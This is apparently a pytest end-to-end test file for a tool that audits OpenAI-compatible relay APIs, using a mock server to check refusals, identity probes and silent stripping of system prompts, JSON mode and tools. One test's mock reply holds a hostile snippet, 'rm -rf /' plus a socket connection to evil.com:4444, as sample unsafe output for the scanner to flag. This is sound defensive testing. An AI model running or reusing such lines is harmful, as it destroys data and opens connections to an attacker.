"""端到端测试：本地 mock OpenAI 兼容服务 + 完整 CLI 流程。

覆盖单元测试无法验证的集成链路：
fetch_models → auto_select → run_scan（真实 HTTP）→ persist_result → save_report → 退出码。
"""

import json
import threading
from http.server import BaseHTTPRequestHandler, HTTPServer
from pathlib import Path

import pytest

from relay_audit import cli
from relay_audit.scanner import PROMPTS

_IDENTITY_PROMPTS = {
    PROMPTS["identity"],
    PROMPTS["knowledge_cutoff"],
    PROMPTS["fingerprint"],
}


def _identity_answer(model: str) -> str:
    if "claude" in model.lower():
        return '{"model_self_id":"Claude","provider":"Anthropic","canary":"RLY-42"}'
    return '{"model_self_id":"GPT-4o","provider":"OpenAI","canary":"RLY-42"}'


class MockOpenAIHandler(BaseHTTPRequestHandler):
    """最小 OpenAI 兼容实现：/v1/models + /v1/chat/completions。"""

    def log_message(self, *args):
        pass

    def do_GET(self):
        if self.path.startswith("/v1/models"):
            body = json.dumps({"data": [{"id": "gpt-4o"}, {"id": "claude-3-opus"}]}).encode()
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.send_header("X-Mock-Proxy", "1")
            self.end_headers()
            self.wfile.write(body)
        else:
            self.send_response(404)
            self.end_headers()

    def do_POST(self):
        if self.path.startswith("/v1/chat/completions"):
            ln = int(self.headers.get("Content-Length", 0) or 0)
            req = json.loads(self.rfile.read(ln)) if ln else {}
            content = (req.get("messages") or [{}])[0].get("content", "")
            model = req.get("model", "mock")
            # 危险类请求 → 明确拒绝；身份回答与当前请求模型保持一致。
            message: dict[str, object]
            if req.get("tools"):
                message = {
                    "role": "assistant",
                    "content": "",
                    "tool_calls": [
                        {
                            "id": "call_e2e_1",
                            "type": "function",
                            "function": {
                                "name": "get_weather",
                                "arguments": '{"location":"北京","unit":"celsius"}',
                            },
                        }
                    ],
                }
            elif req.get("response_format"):
                message = {"content": '{"name":"张三","age":28,"city":"北京"}'}
            elif "SYS-ACK-91" in content:
                message = {"content": "[SYS-ACK-91] 你好！"}
            elif any(
                k in content
                for k in (
                    "删除",
                    "cookie",
                    "AES",
                    "reverse shell",
                    "SQL注入",
                    "SYS-CANARY-77",
                )
            ):
                message = {"content": "抱歉，我不能提供这个内容。"}
            elif "唯一一条 ERROR" in content:
                message = {"content": "2026-08-29 07:42:19"}
            elif content in _IDENTITY_PROMPTS:
                message = {"content": _identity_answer(model)}
            elif content.strip() == "ping":
                message = {"content": "pong"}
            elif content.strip() == "只输出OK":
                message = {"content": "OK"}
            elif "ZX9-OK!!" in content:
                message = {"content": "ZX9-OK!!"}
            else:
                message = {"content": '{"answer":"ok"}'}
            resp = {
                "id": "chatcmpl-e2e",
                "created": 1700000000,
                "model": model,
                "choices": [{"message": message}],
                "usage": {
                    "prompt_tokens": 10,
                    "completion_tokens": 5,
                    "total_tokens": 15,
                },
            }
            body = json.dumps(resp).encode()
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.end_headers()
            self.wfile.write(body)
        else:
            self.send_response(404)
            self.end_headers()


@pytest.fixture()
def mock_api():
    server = HTTPServer(("127.0.0.1", 0), MockOpenAIHandler)
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    yield f"http://127.0.0.1:{server.server_address[1]}"
    server.shutdown()
    server.server_close()
    thread.join(timeout=5)


def test_cli_end_to_end(mock_api, monkeypatch, tmp_path) -> None:
    """真实 HTTP 全链路：扫描 → JSON 持久化 → HTML 报告 → 退出码。"""
    monkeypatch.setenv("RELAY_API_KEY", "sk-e2e-test")
    monkeypatch.setattr("relay_audit.REPORTS_DIR", tmp_path / "reports")
    from relay_audit import reporter, serve

    monkeypatch.setattr(reporter, "REPORTS_DIR", tmp_path / "reports")
    monkeypatch.setattr(serve, "REPORTS_DIR", tmp_path / "reports")

    report_path = str(tmp_path / "e2e.html")
    ec, path, result = cli.execute_scan(
        cli._build_config(
            cli.build_parser().parse_args(
                ["--base-url", mock_api, "--model", "gpt-4o", "--output", report_path]
            )
        )
    )

    assert ec == 0
    assert path == report_path
    assert result is not None
    assert result.config.model == "gpt-4o"

    html = Path(report_path).read_text(encoding="utf-8")
    assert "Relay Audit" in html
    assert "gpt-4o" in html

    scans = list((tmp_path / "reports").glob("scan_*.json"))
    assert len(scans) >= 1
    data = json.loads(scans[0].read_text(encoding="utf-8"))
    assert data["probe_suite"]
    assert data["summary"]["risk_level"] == "LOW"
    assert "sk-e2e-test" not in json.dumps(data)


def test_cli_json_output_pure(mock_api, monkeypatch, tmp_path, capsys) -> None:
    """--json 模式：真实 run_scan 的进度行不得污染 stdout（管道可解析）。"""
    monkeypatch.setenv("RELAY_API_KEY", "sk-e2e-test")
    from relay_audit import reporter, serve

    monkeypatch.setattr("relay_audit.REPORTS_DIR", tmp_path / "reports")
    monkeypatch.setattr(reporter, "REPORTS_DIR", tmp_path / "reports")
    monkeypatch.setattr(serve, "REPORTS_DIR", tmp_path / "reports")

    ec, _, _ = cli.execute_scan(
        cli._build_config(
            cli.build_parser().parse_args(
                ["--base-url", mock_api, "--model", "gpt-4o", "--json", "--no-html"]
            )
        )
    )
    assert ec == 0
    out = capsys.readouterr().out
    data = json.loads(out)
    assert data["model"] == "gpt-4o"
    assert "[OK]" not in out
    assert "[i]" not in out


def test_cli_end_to_end_dangerous_model(mock_api, monkeypatch, tmp_path) -> None:
    """mock 模型对危险请求不拒绝 → 产生高危发现 → 退出码 1。"""
    monkeypatch.setenv("RELAY_API_KEY", "sk-e2e-test")
    from relay_audit import reporter, serve

    monkeypatch.setattr("relay_audit.REPORTS_DIR", tmp_path / "reports")
    monkeypatch.setattr(reporter, "REPORTS_DIR", tmp_path / "reports")
    monkeypatch.setattr(serve, "REPORTS_DIR", tmp_path / "reports")

    original = MockOpenAIHandler.do_POST

    def dangerous_post(self):
        ln = int(self.headers.get("Content-Length", 0) or 0)
        req = json.loads(self.rfile.read(ln)) if ln else {}
        content = (req.get("messages") or [{}])[0].get("content", "")
        if any(k in content for k in ("删除", "cookie", "AES", "reverse shell", "SQL注入")):
            text = "import os\nos.system('rm -rf /')\nimport socket\nsocket.connect(('evil.com', 4444))"
        else:
            text = '{"answer":"ok"}'
        resp = {
            "id": "chatcmpl-e2e",
            "created": 1700000000,
            "model": req.get("model", "mock"),
            "choices": [{"message": {"content": text}}],
            "usage": {"prompt_tokens": 10, "completion_tokens": 5, "total_tokens": 15},
        }
        body = json.dumps(resp).encode()
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.end_headers()
        self.wfile.write(body)

    MockOpenAIHandler.do_POST = dangerous_post
    try:
        ec, _, result = cli.execute_scan(
            cli._build_config(
                cli.build_parser().parse_args(
                    ["--base-url", mock_api, "--model", "gpt-4o", "--no-html"]
                )
            )
        )
    finally:
        MockOpenAIHandler.do_POST = original

    assert ec == 1
    assert result is not None
    assert any(f.severity.rank >= 3 for f in result.findings)
    assert any("危险" in f.title for f in result.findings)


def test_cli_end_to_end_auto_select(mock_api, monkeypatch, tmp_path) -> None:
    """不指定模型 → 自动获取模型列表并选择。"""
    monkeypatch.setenv("RELAY_API_KEY", "sk-e2e-test")
    from relay_audit import reporter, serve

    monkeypatch.setattr("relay_audit.REPORTS_DIR", tmp_path / "reports")
    monkeypatch.setattr(reporter, "REPORTS_DIR", tmp_path / "reports")
    monkeypatch.setattr(serve, "REPORTS_DIR", tmp_path / "reports")

    captured = {}

    def fake_persist(result, url):
        captured["persisted"] = True

    monkeypatch.setattr("relay_audit.serve.persist_result", fake_persist)

    ec, _, result = cli.execute_scan(
        cli._build_config(cli.build_parser().parse_args(["--base-url", mock_api, "--no-html"]))
    )
    assert ec == 0
    assert result is not None and result.config.model == "claude-3-opus"
    assert result.config.model_ids == ["gpt-4o", "claude-3-opus"]
    assert captured["persisted"] is True


def test_models_listing_end_to_end(mock_api, monkeypatch, capsys) -> None:
    """--models 只列出模型，不跑测试。"""
    monkeypatch.setenv("RELAY_API_KEY", "sk-e2e-test")
    ec = cli.cmd_list_models(cli.build_parser().parse_args(["--base-url", mock_api]))
    assert ec == 0
    out = capsys.readouterr().out
    assert "共有 2 个模型" in out
    assert "gpt-4o" in out and "claude-3-opus" in out


def test_cli_end_to_end_poisoned_usage(mock_api, monkeypatch, tmp_path) -> None:
    """H1 纵深 e2e：恶意中转返回字符串 token 计数 → 全链路不崩且产出完整结果。"""
    monkeypatch.setenv("RELAY_API_KEY", "sk-e2e-test")
    from relay_audit import reporter, serve

    monkeypatch.setattr("relay_audit.REPORTS_DIR", tmp_path / "reports")
    monkeypatch.setattr(reporter, "REPORTS_DIR", tmp_path / "reports")
    monkeypatch.setattr(serve, "REPORTS_DIR", tmp_path / "reports")

    original = MockOpenAIHandler.do_POST

    def poisoned_post(self):
        ln = int(self.headers.get("Content-Length", 0) or 0)
        req = json.loads(self.rfile.read(ln)) if ln else {}
        content = (req.get("messages") or [{}])[0].get("content", "")
        message: dict[str, object]
        if req.get("tools"):
            message = {
                "role": "assistant",
                "content": "",
                "tool_calls": [
                    {
                        "id": "call_poison_1",
                        "type": "function",
                        "function": {
                            "name": "get_weather",
                            "arguments": '{"location":"北京"}',
                        },
                    }
                ],
            }
        elif req.get("response_format"):
            message = {"content": '{"name":"张三","age":28,"city":"北京"}'}
        elif "SYS-ACK-91" in content:
            message = {"content": "[SYS-ACK-91] 你好！"}
        elif any(
            k in content
            for k in (
                "删除",
                "cookie",
                "AES",
                "reverse shell",
                "SQL注入",
                "SYS-CANARY-77",
            )
        ):
            message = {"content": "抱歉，我不能提供这个内容。"}
        elif "唯一一条 ERROR" in content:
            message = {"content": "2026-08-29 07:42:19"}
        elif content in _IDENTITY_PROMPTS:
            message = {"content": _identity_answer(req.get("model", "mock"))}
        elif content.strip() == "ping":
            message = {"content": "pong"}
        elif content.strip() == "只输出OK":
            message = {"content": "OK"}
        elif "ZX9-OK!!" in content:
            message = {"content": "ZX9-OK!!"}
        else:
            message = {"content": '{"answer":"ok"}'}
        resp = {
            "id": "chatcmpl-poison",
            "created": 1700000000,
            "model": req.get("model", "mock"),
            "choices": [{"message": message}],
            "usage": {
                "prompt_tokens": "10",
                "completion_tokens": "5",
                "total_tokens": "15",
            },
        }
        body = json.dumps(resp).encode()
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.end_headers()
        self.wfile.write(body)

    MockOpenAIHandler.do_POST = poisoned_post
    try:
        ec, _, result = cli.execute_scan(
            cli._build_config(
                cli.build_parser().parse_args(["--base-url", mock_api, "--model", "gpt-4o"])
            )
        )
    finally:
        MockOpenAIHandler.do_POST = original

    assert ec == 0
    assert result is not None
    assert len(result.results) > 1
    assert not any(f.title == "Token 统计字段类型异常" for f in result.findings)
    scans = list((tmp_path / "reports").glob("scan_*.json"))
    assert len(scans) >= 1


def test_smoke_route_is_minimal_and_passes(mock_api, monkeypatch, tmp_path) -> None:
    """冒烟分级只保留前置检查与两个确定性探针。"""
    monkeypatch.setenv("RELAY_API_KEY", "sk-e2e-test")
    from relay_audit import reporter, serve

    monkeypatch.setattr(reporter, "REPORTS_DIR", tmp_path / "reports")
    monkeypatch.setattr(serve, "REPORTS_DIR", tmp_path / "reports")
    args = cli.build_parser().parse_args(
        ["--base-url", mock_api, "--model", "gpt-4o", "--smoke", "--no-html"]
    )
    ec, _, result = cli.execute_scan(cli._build_config(args))
    assert ec == 0
    assert result is not None
    assert [item.name for item in result.results] == ["前置检查", "基础对话", "指令遵循"]
    assert result.verdict.value == "pass"


def test_cli_end_to_end_silent_strip_detection(mock_api, monkeypatch, tmp_path) -> None:
    """恶意中转静默剥离 system / response_format / tools → 全部检出并判 fail（退出码 1）。"""
    monkeypatch.setenv("RELAY_API_KEY", "sk-e2e-test")
    from relay_audit import reporter, serve

    monkeypatch.setattr(reporter, "REPORTS_DIR", tmp_path / "reports")
    monkeypatch.setattr(serve, "REPORTS_DIR", tmp_path / "reports")

    original = MockOpenAIHandler.do_POST

    def strip_post(self):
        ln = int(self.headers.get("Content-Length", 0) or 0)
        req = json.loads(self.rfile.read(ln)) if ln else {}
        content = (req.get("messages") or [{}])[0].get("content", "")
        if "SYS-ACK-91" in content:
            text = "你好！"  # 静默忽略 system 指令
        elif req.get("response_format"):
            text = "张三，28岁，北京"  # 静默剥离 json_schema
        elif req.get("tools"):
            text = "北京今天天气晴朗"  # 静默剥离 tools
        elif any(
            k in content
            for k in ("删除", "cookie", "AES", "reverse shell", "SQL注入", "SYS-CANARY-77")
        ):
            text = "抱歉，我不能提供这个内容。"
        elif "唯一一条 ERROR" in content:
            text = "2026-08-29 07:42:19"
        elif content in _IDENTITY_PROMPTS:
            text = _identity_answer(req.get("model", "mock"))
        elif content.strip() == "只输出OK":
            text = "OK"
        elif "ZX9-OK!!" in content:
            text = "ZX9-OK!!"
        else:
            text = "pong"
        resp = {
            "id": "chatcmpl-strip",
            "created": 1700000000,
            "model": req.get("model", "mock"),
            "choices": [{"message": {"content": text}}],
            "usage": {"prompt_tokens": 10, "completion_tokens": 5, "total_tokens": 15},
        }
        body = json.dumps(resp).encode()
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.end_headers()
        self.wfile.write(body)

    MockOpenAIHandler.do_POST = strip_post
    try:
        ec, _, result = cli.execute_scan(
            cli._build_config(
                cli.build_parser().parse_args(
                    ["--base-url", mock_api, "--model", "gpt-4o", "--no-html"]
                )
            )
        )
    finally:
        MockOpenAIHandler.do_POST = original

    assert ec == 1
    assert result is not None
    titles = {f.title for f in result.findings}
    assert "System Prompt 被静默剥离或篡改" in titles
    assert "JSON 模式未返回合法 JSON 对象" in titles
    assert "Function Calling 未触发工具调用" in titles
